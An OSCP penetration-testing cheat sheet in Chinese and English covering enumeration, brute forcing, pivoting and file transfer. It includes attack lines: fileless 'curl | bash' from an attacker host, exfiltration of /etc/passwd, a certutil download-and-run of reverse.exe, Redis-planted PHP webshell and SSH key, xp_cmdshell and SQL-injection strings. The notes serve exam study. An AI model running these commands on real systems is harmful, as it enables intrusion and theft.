# OSCP Quick Reference — Consolidated Notes

> 命令与原有 `#` 备注保留；四份笔记按主题重排，原有细节和示例尽量不删。个别重复命令仍保留在其对应主题中；原笔记中的工具选项和版本相关写法按原样收录。

## 目录

1. [网络、服务与 Web 枚举](#01-网络服务与-web-枚举)
2. [专项技术与常用工具](#02-专项技术与常用工具)
3. [Linux 本地枚举与提权](#03-linux-本地枚举与提权)
4. [Windows 本地枚举与提权](#04-windows-本地枚举与提权)
5. [补充命令与零散技巧](#05-补充命令与零散技巧第四份)
6. [Active Directory](#06-active-directory)

---
(site:github.com OR site:gist.github.com OR site:gitlab.com OR site:codeberg.org OR site:sourceforge.net OR site:bitbucket.org OR site:exploit-db.com OR site:packetstormsecurity.com OR site:pocindex.io OR site:raw.githubusercontent.com OR site:git.sr.ht) (filetype:py OR filetype:rb OR filetype:sh OR filetype:ps1 OR filetype:php OR filetype:pl OR filetype:txt OR filetype:bat OR filetype:cmd OR filetype:psm1 OR filetype:hta OR filetype:aspx OR filetype:asp OR filetype:jsp OR filetype:java OR filetype:js OR filetype:go OR filetype:c OR filetype:cpp OR filetype:cs OR filetype:jar OR filetype:war OR filetype:zip OR filetype:7z OR filetype:tar OR filetype:gz OR filetype:yaml OR filetype:yml OR filetype:json OR filetype:xml OR filetype:md)

site:github.com filetype:py

wget https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
chmod +x pspy64
./pspy64

python 缺少包的时候
sudo apt update
sudo apt install python3-pyfiglet -y

| 程序   | 常见 Escape                           |
| ---- | ----------------------------------- |
| less | `!/bin/bash`                        |
| more | `!/bin/bash`（视运行环境而定）               |
| vim  | `:!/bin/bash`                       |
| man  | `!/bin/bash`（通常通过 less）             |
| awk  | `awk 'BEGIN {system("/bin/bash")}'` |
| find | `find . -exec /bin/bash \;`         |

wget 和 curl 整理

# 指定文件名
wget http://$LHOST:$PORT/shell.sh -O /tmp/shell.sh
# 静默下载
wget -q http://$LHOST:$PORT/shell.sh -O /tmp/shell.sh
# 不保存文件，输出到标准输出
wget -qO- http://$LHOST:$PORT/shell.sh

# 下载并保留原文件名
curl -O http://$LHOST:$PORT/file
# 下载并指定保存路径
curl http://$LHOST:$PORT/file -o /tmp/file
# 静默下载
curl -s http://$LHOST:$PORT/file -o /tmp/file
# 不落地，直接输出内容
curl -s http://$LHOST:$PORT/shell.sh

**不落地执行（Fileless）**
# wget + bash
wget -qO- http://$LHOST:$PORT/shell.sh | bash
# curl + bash
curl -fsSL http://$LHOST:$PORT/shell.sh | bash
# wget + Python
wget -qO- http://$LHOST:$PORT/script.py | python3
# curl + Python
curl -fsSL http://$LHOST:$PORT/script.py | python3

```
curl -fsSL http://$LHOST/shell.sh | /bin/bash
```
shell.sh 里面可以就是python3 -c ‘import’


POST上传
curl -X POST http://$LHOST:8000/upload -F "file=@/etc/passwd"




 代理相关的命令
```
# Variables
TARGET_IP=192.168.121.189
PROXY=http://$TARGET_IP:3128

# Test Squid Proxy
curl -v -x $PROXY http://example.com/

# Discover internal HTTP services
for PORT in {1..10000}; do CODE=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 1 -x $PROXY http://127.0.0.1:$PORT/); [ "$CODE" != "000" ] && echo "[+] Port $PORT : HTTP $CODE"; done

# Access internal Web
curl -i -x $PROXY http://127.0.0.1:8080/

# Access phpMyAdmin
curl -i -x $PROXY http://127.0.0.1:8080/phpmyadmin/

gobuster dir -u $URL -w /usr/share/wordlists/dirb/common.txt --proxy $PROXY -x php,txt,html
```

- `.htpasswd` = 账号密码库
- `.htaccess` = 开启认证、指定去哪读密码库
```
curl --user offsec:elite 192.168.68.46:242/pwn.php
```

```
 WebDAV
 
 cadaver http://$IP
 
 locate cmdasp.aspx                                                              
/usr/share/webshells/aspx/cmdasp.aspx

impacket-GetLAPSPassword hutch.offsec/fmcsorley:CrabSharkJellyfish192 -dc-ip 192.168.105.122

nxc ldap 192.168.105.122 -u fmcsorley -p CrabSharkJellyfish192 -M laps
```

CMD`&&`A 成功 → 执行 B
CMD`&`一定先后执行 A、B（不管 A 成败）
CMD`;`**不做命令分隔，无效**
PowerShell 5.1`;`一定先后执行 A、B
PowerShell 5.1`&&`❌ 不识别，报错
PowerShell 7+`;` / `&&`都支持；&& 代表成功才跑

```
nc -lvnp 9001 > capture.cap      #文件传输
```
```
nc KALI_IP 9001 < /root/capture.cap
```


PIVOTING

├── 1. Ligolo-ng
│   │
│   ├── Kali - Proxy
│   │   sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601 -api-laddr 127.0.0.1:9090    # 这是开始控制台
    listener_add --addr 127.0.0.1:1433 --to 127.0.0.1:1433 --tcp  # 这是 加多一个东西，的机器智能对127.0.0.2
│   │
│   ├── Windows - Agent
│   │   .\agent.exe -connect 192.168.45.152:11601 -ignore-cert
.\agent.exe -ArgumentList "-connect 192.168.45.152:11601 -ignore-cert"
Start-Process .\agent.exe -ArgumentList "-connect 192.168.45.152:11601","-ignore-cert" -WindowStyle Hidden

	agent -connect 192.168.45.193:11601 -ignore-cert
│   │

│   │   后台运行，不占据当前 Shell：
│   │   .\agent.exe -ArgumentList "-connect 192.168.45.152:11601 -ignore-cert"
│   │
│   │   Start-Process .\agent.exe -ArgumentList "-connect 192.168.45.152:11601","-ignore-cert" -WindowStyle Hidden
│   │
│   │   注意：以上命令记得修改 Kali IP。
│   │
│   ├── Kali - TUN
│   │   sudo ip tuntap add user $(whoami) mode tun ligolo
│   │   sudo ip link set ligolo up
│   │   sudo ip route add 172.16.167.0/24 dev ligolo                    sudo ip route add 240.0.0.1/32  dev ligolo
│   │ 
│   ├── Ligolo Session
│   │   session
│   │   start
│   │
│   │   备注：
│   │   - 如果 TUN 还是 DOWN，检查网卡状态。
│   │   - 可以在隔壁终端执行 start。
│   │   - start 之后应该变成 UP。
│   │   - 内网网段根据靶机实际情况修改。
│   │
│   └── Verify
│       ip link show ligolo
│       ip route
│
├── 2. Chisel - Reverse Port Forwarding
│   │
│   ├── Kali - Server
│   │   chisel server -p 8088 --reverse
│   │
│   ├── Windows - Client
│   │   .\chisel.exe client 192.168.45.152:8088 R:1433:127.0.0.1:1433         第一个是kali 牺牲的 第二个是kali调用访问  第三个是目标

以下说pivot 成功后的访问案例
```
impacket-mssqlclient HACK/alice.wonderland:'NewPass123!'@127.0.0.1 -windows-auth -port 1433
impacket-mssqlclient DOMAIN/USER:'PASSWORD'@TUNNEL_HOST -windows-auth -port TUNNEL_PORT

```


    chmod 777 chisel_linux　
│   │    chisel_linux client 192.168.45.193:8088 R:3306:127.0.0.1:3306
     chisel_linux client 192.168.45.193:8088 R:3306                                我看到别人的简化版，测试成功

│   └── Kali - Access MySQL
│       mysql -h 127.0.0.1 -P 3306 -u root --skip-ssl
│
├── 3. SSH - Local Port Forwarding
│   │
│   ├── Kali - Establish Tunnel
│   │   ssh -N -L 8080:172.17.0.2:8080 aubreanna@10.49.162.139
│   │    ssh -N -L <自己>:127.0.0.1 :<目标> aubreanna@10.49.162.139

socat.exe  

socat.exe TCP-LISTEN:9000,fork TCP:INTERNAL_MSSQL_IP:1433


│   ├── Access Internal Service
	│   │   http://127.0.0.1:<自己>
│   │
│   └── Notes
│       - 第一个 IP/端口是 Kali 本地访问入口。
│       - 第二个 IP/端口是 SSH 服务器能够访问的内网目标。
│       - 172.17.0.2 根据靶场实际内网 IP 修改。 一般是 127.0.0.1 ， 按照靶机里面的写，但是自己访问永远都是127.0.0.1
│       - 完成后使用 127.0.0.1:8080 访问。



## 01. 网络、服务与 Web 枚举

OSCP QUICK REFERENCE — MY
=============================

	
### 01. ENUMERATION!

#### SETUP

echo "$IP " | sudo tee -a /etc/hosts                                        linux
echo "$IP $DOMAIN" >> C:\Windows\System32\drivers\etc\hosts                        windows
#### NMAP

sudo nmap -p- -Pn -T4 --min-rate 3000 $IP -oN nmap-allports.txt; sudo nmap -sC -sV -Pn -p$(grep -oP '^\d+(?=/tcp\s+open)' nmap-allports.txt | paste -sd,) $IP -oN nmap-services.txt
sudo nmap -sV --script "vuln,vulners" -T4 $IP	

sudo nmap -p- -Pn -T4 --min-rate 4000 -oN nmap-all.txt $IP 
echo '' | cut -d/ -f1 | paste -sd,
sudo nmap -sC -sV -p --min-rate 5000 -T5 -oN nmap-detail.txt $IP
sudo nmap -p- -sC -sV -oN nmap-all-safe.txt $IP
sudo nmap -sU --top-ports 100 $IP
sudo nmap -sU -p $PORT -sV $IP
ls -1 /usr/share/nmap/scripts/smb*
nmap -p3000 -sV --script http-title,http-headers,http-enum $IP

#### WEB ENUMERATION   优先用 raft 的目录  ， /directory-list-2.3-medium 兜底

# （旧）Directory enumeration
gobuster dir -e -u http://$IP/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -t 50                         # -k  https 的时候-k 跳过认证 
gobuster dir -e -u http://$IP/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak,zip -t 50
feroxbuster -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,txt,html,bak,zip,conf,old   -t 100 -d 3	  # -s 200,301,302,403



#### VHOST
gobuster vhost -u http://$IP -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain --domain $DOMAIN
ffuf -u http://$IP:8000/ \
-H "Host: FUZZ.$DOMAIN" \
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
-fs SIZE



feroxbuster -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 100 -d 3

ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt     # -fc -fs -fw
-fc 404       # Filter Status Code：过滤指定 HTTP 状态码
-mc 200,301   # Match Status Code：只显示指定 HTTP 状态码
-fs 1234      # Filter Size：过滤指定响应字节大小
-fw 10        # Filter Words：过滤指定响应单词数量
-fl 20        # Filter Lines：过滤指定响应行数
-t 100        # 加快
fuzz  -w $WORDLIST -u $URL/FUZZ -x http://127.0.0.1:8082   #这样就可以同步到burpsuit

Cookies
   gobuster   -H "Cookie: PHPSESSID=abcdef123456; security=low"  
   ffuf       -b PHPSESSID=abcdef123456


# Web Enumeration

## 1. Directory Brute Force

```
gobuster dir -u http://$IP/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50
gobuster dir -u http://$IP/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak,zip -t 50
gobuster dir -e -u https://$IP/ -w $WORDLIST -k -t 50

feroxbuster -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,txt,html,bak,zip,conf,old -t 100 -d 3 

ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 100
```

## 2. File Brute Force

```
# File Enumeration
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -t 100

# File Extension Fuzzing
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -e .php,.html,.txt,.bak,.zip,.conf,.old -t 100

# Directory + File Enumeration
gobuster dir -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -x php,html,txt,bak,zip,conf,old -t 50

# Feroxbuster Recursive Enumeration
feroxbuster -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,html,txt,bak,zip,conf,old -t 100 -d 3
```


## 3. Parameter / API Fuzzing

```
# GET Parameter Fuzzing
ffuf -u http://$IP/index.php?FUZZ=test -w $WORDLIST

# POST Parameter Fuzzing
ffuf -u http://$IP/login -X POST -d "username=FUZZ&password=test" -H "Content-Type: application/x-www-form-urlencoded" -w $WORDLIST

# Header Fuzzing
ffuf -u http://$IP/ -H "FUZZ: test" -w $WORDLIST

# Burp Suite Proxy
ffuf -u http://$IP/FUZZ -w $WORDLIST -x http://127.0.0.1:8080
```

# Filtering Options(FEROXBUSTER)
-C 404          # Filter Status Code
-S 1234         # Filter Response Size (Bytes)
-W 10           # Filter Word Count
-N 20           # Filter Line Count

## 4. Filtering Options (FFUF)

```
-fc 404       # Filter Status Code
-mc 200,301   # Match Status Code
-fs 1234      # Filter Response Size
-fw 10        # Filter Word Count
-fl 20        # Filter Line Count
-t 100        # Threads
```

## 5. Cookies / Authentication

```
# Gobuster Cookie
gobuster dir -u http://$IP/ -w $WORDLIST -H "Cookie: PHPSESSID=abcdef123456; security=low"

# FFUF Cookie
ffuf -u http://$IP/FUZZ -w $WORDLIST -b "PHPSESSID=abcdef123456; security=low"

# Authorization Header
ffuf -u http://$IP/FUZZ -w $WORDLIST -H "Authorization: Bearer TOKEN"
```

## 7. Wordlists

### Directory

```
/usr/share/wordlists/dirb/common.txt
/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
```
/usr/share/wordlists/dirb/common.txt \
/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt \
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
/usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt \
/usr/share/seclists/Discovery/Web-Content/CGIs.txt \
/usr/share/seclists/Discovery/Web-Content/quickhits.txt
```

```

### Files

```
/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
/usr/share/seclists/Discovery/Web-Content/raft-large-files.txt
```

### VHOST / DNS

```
/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

## 3. VHOST Enumeration

```
# Gobuster VHOST
gobuster vhost -u http://$IP -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain --domain $DOMAIN

# FFUF VHOST
ffuf -u http://$IP/ -H "Host: FUZZ.$DOMAIN" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs SIZE

# Verify VHOST
curl -i -H "Host: admin.$DOMAIN" http://$IP/

# Add VHOST to /etc/hosts when necessary
echo "$IP admin.$DOMAIN" | sudo tee -a /etc/hosts
```

## 8. Useful HTTP Verification

```
curl -i http://$IP/
curl -I http://$IP/
curl -k -i https://$IP/
curl -i -H "Host: $DOMAIN" http://$IP/
curl -i -H "Cookie: PHPSESSID=abcdef123456" http://$IP/
```



# HTTP fingerprinting
curl -i http://$IP/
curl -I http://$IP/
whatweb -a 3 http://$IP/

# CMS! enumeration
wpscan --url http://$IP/ -e u,p,t
wpscan --url http://$IP -e ap,at,u
wpscan --url http://$IP/ -e u,ap,t --plugins-detection aggressive
wpscan --url -u http://$IP/ -w /usr/share/wordlists/dirb/common.txt   # http://$IP/wp_admin    如果是这种路径 就是错误的，主页再前面一个页面
wpscan --url http://$IP/ --usernames admin --passwords /usr/share/wordlists/rockyou.txt    # bruteforce
wpscan --url http://10.49.162.139/blog -U admin -P /usr/share/wordlists/rockyou.txt --password-attack xmlrpc

joomscan -u http://$IP/
joomscan -u http://$IP/ -ec -et -eb --enumerate-users -r -o joom_report.txt

droopescan scan drupal -u http://$IP/

# WebDAV
curl -i -X OPTIONS http://$IP:8082/
cadaver http://$IP:8082/fs/

NOTE: Gobuster `-b` excludes status codes; `-s` includes only specified status codes. Example: gobuster dir -u http://$IP/ -w common.txt -s 200 -b 301,404.
NOTE: dirsearch `-i 200` targets responses with status 200.
NOTE: CMS mapping: WordPress→WPScan; Joomla→Joomscan; Drupal/SilverStripe→Droopescan; Magento→Magescan.
NOTE: WebDAV: OPTIONS reveals supported methods; cadaver can interact with a WebDAV share.

#### FTP

ftp $IP
ftp anonymous@$IP $port
binary
prompt off
mget *
# 一行命令直接递归拉取FTP全部目录和文件
lftp -u anonymous,anonymous ftp://$IP -e "mirror . /local_save_folder; exit"

passive, recurse ON, prompt off, mget *.

wget -r ftp://anonymous:anonymous@$IP/
curl -u "$USER:$PASS" ftp://$IP/



#### SMTP

sudo nmap -p25,465,587 --min-rate 5000 -T5 --script smtp-enum-users,smtp-commands $IP

nc -nv $IP 25

NOTE: SMTP interaction: EHLO kali; VRFY root; VRFY admin.

#### SMB

sudo nmap -p139,445 --min-rate 5000 -T5 --script smb-enum-shares,smb-enum-users $IP
enum4linux-ng -A $IP
smbclient -L //$IP -N
smbclient //$IP/$SHARE -N
netexec smb $IP
netexec smb $IP -u $USER -p $PASS
netexec smb $IP -u $USER -p $PASS --shares


#### REDIS

redis-cli -h $IP -p 6379 
redis-cli -h $IP -p 6379 INFO    # 这个是外面交互 
# 探测
INFO
CONFIG GET dir
CONFIG GET dbfilename

# 写公钥 payload
CONFIG SET dir "/root/.ssh"
CONFIG SET dbfilename "authorized_keys"
SET hackkey "\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ...你的公钥...\n\n"
SAVE

# 写webshell payload（改路径）
CONFIG SET dir "/var/www/html"
CONFIG SET dbfilename "shell.php"
SET webshell "<?php eval(@$_POST['cmd']);?>"
SAVE

<?php phpinfo(); ?>      

NOTE: Redis workflow: INFO → version → auth → CONFIG → keyspace → research relevant RCE/module possibilities.

#### SSH

ssh $USER@$IP
ssh 'CONTROLLER\Administrator'@10.49.135.10              domain
ssh -p $PORT $USER@$IP
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://$IP
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ssh://$IP
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ssh://$IP:2222                   2222非默认端口



#### HTTP / WEB MANUAL ENUMERATION

curl -L http://$IP/
curl -v http://$IP/
curl -vk https://$IP/
whatweb -a 3 http://$IP/
#### SNMP   UDP 161

snmpbulkwalk -c public -v2c $IP .
snmpbulkwalk -c public -v2c $IP NET-SNMP-EXTEND-MIB::nsExtendObjects

snmp-check $IP
snmpwalk -v1 -c public $IP .
nmap -p161 -sU -sV $IP
snmpwalk -v1 -c public $IP > snmpwalk.txt
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt $IP     # 这个是扫community 的
snmpwalk -v1 -c $COMMUNITY $IP .
snmpwalk -v2c -c public $IP .       # 优先用高版本

NOTE: Common community strings: public, private.
NOTE: Useful OIDs: Users=1.3.6.1.4.1.77.1.2.25; Running Programs=1.3.6.1.2.1.25.4.2.1.2; Installed Software=1.3.6.1.2.1.25.6.3.1.2; TCP Local Ports=1.3.6.1.2.1.6.13.1.3.
NOTE: Search output with: grep -iE "password|passwd|pwd|credential|secret" snmpwalk.txt; grep -iE "pass|pwd|secret|key|token|user|admin|root|config|backup|database|mysql|ssh" snmpwalk.txt; grep -iE "user|login|admin|root" snmpwalk.txt; grep -iE "version|software|package" snmpwalk.txt; grep -iE "process|command|service" snmpwalk.txt; grep -iE "ip|interface|route|gateway" snmpwalk.txt.
NOTE: `--script snmp-brute` is an NSE option fragment from the source.

#### DNS

nmap -p53 -sC -sV $IP
sudo nmap -sU -p53 -sV $IP
dig @$IP $DOMAIN
dig axfr @$IP $DOMAIN


#### RPC / NFS

nmap -p111 -sC -sV $IP
rpcinfo -p $IP
showmount -e $IP
sudo mkdir -p /mnt/nfs
sudo mount -t nfs $IP:/EXPORT /mnt/nfs
ls -la /mnt/nfs
sudo mount -o rw $IP:/tmp /tmp/nfs
mount
cat /etc/fstab
lsblk
lsmod

NOTE: RPC 111 → enumerate RPC services; showmount → enumerate NFS exports; mount → inspect accessible exports.

#### MYSQL

mysql -h $IP -u $USER -p
mysql -h $IP -u $USER -p"$PASS"
mysql -u $USER -p                                     #在shell 里面mysql自己不用 RHOST， 秘密是互动的时候再输入
mysql --skip-ssl-verify-server-cert -h $IP -u $USER -p        #有时候这有这个才能成功                   


SHOW DATABASES;
USE database_name;
SHOW TABLES;
SELECT * FROM table_name;

#### MSSQL

impacket-mssqlclient $USER:$PASS@$IP -windows-auth

EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXECUTE xp_cmdshell 'whoami';

#### POSTGRESQL

psql -h $IP -p $PORT -U $USER -W

psql -h $IP -p 5437 -U postgres             # 超级管理员 postgres：postgres
 \c postgres;                                       #这里查版本号吗
\\l
\c company
\dt
\dt *.*
\d users
SELECT * FROM users;

#### WINDOWS REMOTE ACCESS

xfreerdp /v:$IP /u:$USER /p:$PASS /cert:ignore /dynamic-resolution
evil-winrm -i $IP -u $USER -p $PASS
evil-winrm -i $IP -u $USER -p $PASS -S
impacket-rpcdump $IP

NOTE: RDP=3389; WinRM HTTP=5985; WinRM HTTPS=5986; MSRPC=135.

#### FLAGS / PROOF

type c:\\users\\$USER\\desktop\\proof.txt
type c:\\users\\$USER\\desktop\\local.txt
cat /home/$USER/local.txt
cat /root/proof.txt

---

## 02. 专项技术与常用工具

### 07. SPECIFIC TECHNIQUES!

#### BRUTE FORCE / HYDRA

  # hydra -s $PORT  -f     exit when found
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://$IP
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ssh://$IP
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ftp://$IP
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://$IP
hydra -l $USER -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/index.html:username=^USER^&password=^PASS^:F=FAIL_KeyWord" #关键词是html里面的name 
hydra -l $USER -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/login.php:user=^USER^&pass=^PASS^:F=invalid" -t 4 -V -f   # F 错误信息反馈的部分关键词
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/index.php:fm_usr=^USER^&fm_pwd=^PASS^:F=Login failed. Invalid" -t 4 -V -f
curl -X POST http://10.49.162.139/blog/wp-login.php -d "log=admin&pass=wrongpass&wp-submit=Log+In" |html2text
# 在爆破之前可以用curl 提交表单， 验证是否成功 , 注意失败的时候返回200的才比较好用 302 跳转可能不好用
`-f`：找到第一个有效密码就立刻停止

```
hydra -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt $IP ftp
```  常见 credential 爆破

hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 -s 8080 http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^&from=%2F&Submit=Sign+in:Invalid username or password" -t 4 -f # 本地代理的爆破方式

zip2john secret.zip > zip.hash
john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
john --show zip.hash

zip2john secret.zip > zip.hash
john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
john --show zip.hash

pdf2john.pl secret.pdf > pdf.hash
john pdf.hash  --wordlist=/usr/share/wordlists/rockyou.txt
john --show pdf.hash

ssh2john id_rsa > ssh.hash
john ssh.hash --wordlist=/usr/share/wordlists/rockyou.txt
john --show ssh.hash

NOTE: Hydra `-l` = one username; `-L` = username wordlist; `-p` = one password; `-P` = password wordlist; `-V` = verbose; `-f` = stop after a successful credential is found.
NOTE: For HTTP forms, preserve the target path and failure string/response logic from the application. `/admin/` in the source is a path example.

#### HTTP FUZZING / LOGIN TESTING

curl -i -X POST 'http://$IP/index.html' -d 'username=admin&password=wrongpassword&debug=0'
ffuf -w /usr/share/wordlists/rockyou.txt -X POST -u 'http://$IP/index.html' -d 'username=admin&password=FUZZ&debug=0' -H 'Content-Type: application/x-www-form-urlencoded' -fs 1829

NOTE: First establish a baseline failed response; `-fs` can filter responses by size. The source notes Content-Length 1829 as an example baseline.

#### CREDENTIAL ACCESS

ftp $IP $PORT
ssh -p $PORT $USER@$IP
nc -nv $IP 25
nc -nv $IP 110
nc -nv $IP 143
smbclient //$IP/$SHARE -U $USER
netexec smb $IP -u $USER -p $PASS
netexec smb $IP -u $USER -p $PASS --shares
mysql -h $IP -u $USER -p
mysql -h $IP -u $USER -p"$PASS"
psql -h $IP -U $USER -W
psql -h $IP -p $PORT -U $USER -W
xfreerdp /v:$IP /u:$USER /p:$PASS /cert:ignore
xfreerdp /v:$IP /u:$USER /p:$PASS /cert:ignore /dynamic-resolution
evil-winrm -i $IP -u $USER -p $PASS
evil-winrm -i $IP -u $USER -p $PASS -S

NOTE: Use credentials to validate access across relevant services rather than assuming one successful login means administrator access.

#### CURL

curl -L http://$IP/
curl -v http://$IP/
curl -vk https://$IP/
curl -A "R" http://$IP/
curl -A "Mozilla/5.0" http://$IP/
curl -b "session=ABC123" http://$IP/
curl -c cookies.txt http://$IP/
curl -b cookies.txt http://$IP/
curl -u "$USER:$PASS" http://$IP/
curl -k -u "$USER:$PASS" https://$IP/
curl -X POST http://$IP/login.php -d "username=$USER&password=$PASS"
curl -X POST http://$IP/api/login -H "Content-Type: application/json" -d '{"username":"admin","password":"test"}'
curl -i -X POST "http://$IP/index.php?login=1" -d 'username[]=admin&password[]=test'
curl -i -X OPTIONS http://$IP
curl -H "X-Forwarded-For: 127.0.0.1" http://$IP/
curl http://$IP/ -H "User-Agent: Mozilla/5.0" -H "X-Forwarded-For: 127.0.0.1"
curl -O http://$IP/file.txt
curl -o file.txt http://$IP/file.txt
curl -L -O http://$IP/file.txt
curl -X POST http://$IP/upload -F "file=@shell.php"
curl -X POST http://$IP/upload -F "file=@shell.php" -F "filename=shell.php"   #第一个file是本地文件，第二个file是目标地址，并且可以顺便改名
curl "http://$IP/index.php?cmd=id%20%26%26%20whoami"
curl "http://$IP/index.php?id=1&user=admin"
curl -x http://127.0.0.1:8080 http://$IP/
curl -e "http://$IP/" http://$IP/admin/
curl --connect-timeout 5 http://$IP/
curl -s http://$IP/ | grep -iE 'password|user|admin|version|debug|cms|pass|usr'
curl -s http://$IP/ | grep -iE "version|generator"
curl --path-as-is http://127.0.0.1:8080/../../etc/passwd
curl --path-as-is "http://$IP:3000/public/plugins/alertlist/../../../../../../../../../../../var/lib/grafana/grafana.db" -o grafana.db
curl --user offsec:˜elite 192.168.68.46:242/pwn.php
curl --data-urlencode
curl -G --data-urlencode "search=test&xxx" http://$IP/api # 等价 GET：http://xxx/api?search=test%26xxx      key=value    这里的key不能少
```
curl -G --data-urlencode 'cmd=certutil -urlcache -split -f http://192.168.45.241/reverse.exe C:\Users\Public\reverse.exe && C:\Users\Public\reverse.exe' http://127.0.0.1:81/
```

curl -G -d "user=admin" http://$IP/test     #-d --data 是原版  G 把post 变get


NOTE: `-L` follows redirects; `-v` shows verbose request/response details; `-k` ignores TLS certificate validation; `-A` sets User-Agent; `-b` sends cookies; `-c` saves cookies; `-u` sends basic authentication; `-X` selects method; `-F` sends multipart form data; `-x` uses a proxy; `-e` sets Referer; `--path-as-is` preserves path traversal sequences; `-G` converts `-d` data into URL query parameters.
NOTE: First `-F` with `@` uploads a local file; the second `-F` example sets a filename field.
NOTE: Source includes localhost proxy/path traversal examples; replace only the target-specific values when adapting them.

#### GREP

grep -i "password" file.txt
grep -iE "password|passwd|pwd" file.txt
grep "open" nmap-all.txt
grep -v "proc" file.txt
grep -n "password" file.txt
grep -C 3 "password" file.txt
grep -B 3 "password" file.txt
grep -A 3 "password" file.txt
grep -RniE "password|secret|db_" /var/www/html
grep -RniE "password|mysqli|mysql|PDO|DB_" /var/www/html
find / -writable 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u

cewl!
cewl http://$IP -w wordlist.txt # 从网站内容生成字典
cewl http://$IP-w wordlist.txt # 从 HTTPS 网站生成字典
cewl http://$IP -d 2 -w wordlist.txt # 设置爬取深度为 2
cewl http://$IP -m 6 -w wordlist.txt # 只生成长度至少为 6 的单词

NOTE: `-v` excludes matches; `-n` shows line numbers; `-A`=After; `-B`=Before; `-C`=Context; `-R`=recursive; `-i`=case-insensitive; `-E`=extended regex.
NOTE: Use grep to search credentials, configuration, database strings, service/process output and scan results. --

ssh-keygen!                                    
ssh-keygen -t rsa -f $NAME                          just press enter for the passphrase
ssh-keygen       直接一个这个命令也可以  如何输入名字   rsa
cat id_rsa.pub >> .ssh/authorized_keys

curl -X POST "http://$IP:$PORT/file-upload" \
-F "file=@amaterasu.txt" \
-F "filename=/home/alfredo/.ssh/authorized_keys"

scp!
scp localfile  $USERNAME@remoteIP:/remote/path
scp /payload.exe ariah@192.168.120.209:C:\\users\\ariah\\desktop\\payload.exe       #Windows 
scp kali@$KALI_IP:/home/kali/tools/LinEnum.sh   ./LinEnum.sh
scp kali@$KALI_IP:/home/kali/tools/linpeas.sh   ./linpeas.sh

#### Sql Injection!

admin' OR 1=1-- -
' OR 1=1-- -
' OR '1'='1

http!
certutil -urlcache -f http://ATTACKER_IP/file C:\temp\file



unzip! 

tar -xzvf file.tar.gz # 解压tar/gz包（最常见Linux压缩包）
tar -xjvf file.tar.bz2 # 解压tar/bz2
tar -xJvf file.tar.xz # 解压tar/xz
tar -xvf file.tar # 解压纯tar打包文件（无压缩）
tar -xzvf file.tar.gz -C /tmp # 解压tar.gz到指定目录/tmp
unzip file.zip # 解压zip压缩包
unzip file.zip -d /tmp # 解压zip到指定目录/tmp
unzip -P "Password123" file.zip # 带密码解压zip
7z x file.7z # 7z解压，保留目录结构（推荐！不要用e）
7z x file.rar # 7z解压rar文件
7z x file.zip # 7z解压zip文件
7z l file.7z # 列出压缩包内文件，不解压
7z x file.7z -pPassword123 # 带密码解压7z包 
gunzip file.gz # 解压单独gz文件（非tar包）
gzip -d file.gz # 同gunzip，解压gz
binwalk -e image.jpg # 从图片/固件提取内嵌文件
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt file.zip # 爆破zip密码
7z2john file.7z > hash.txt # 提取7z压缩包hash用于john爆破
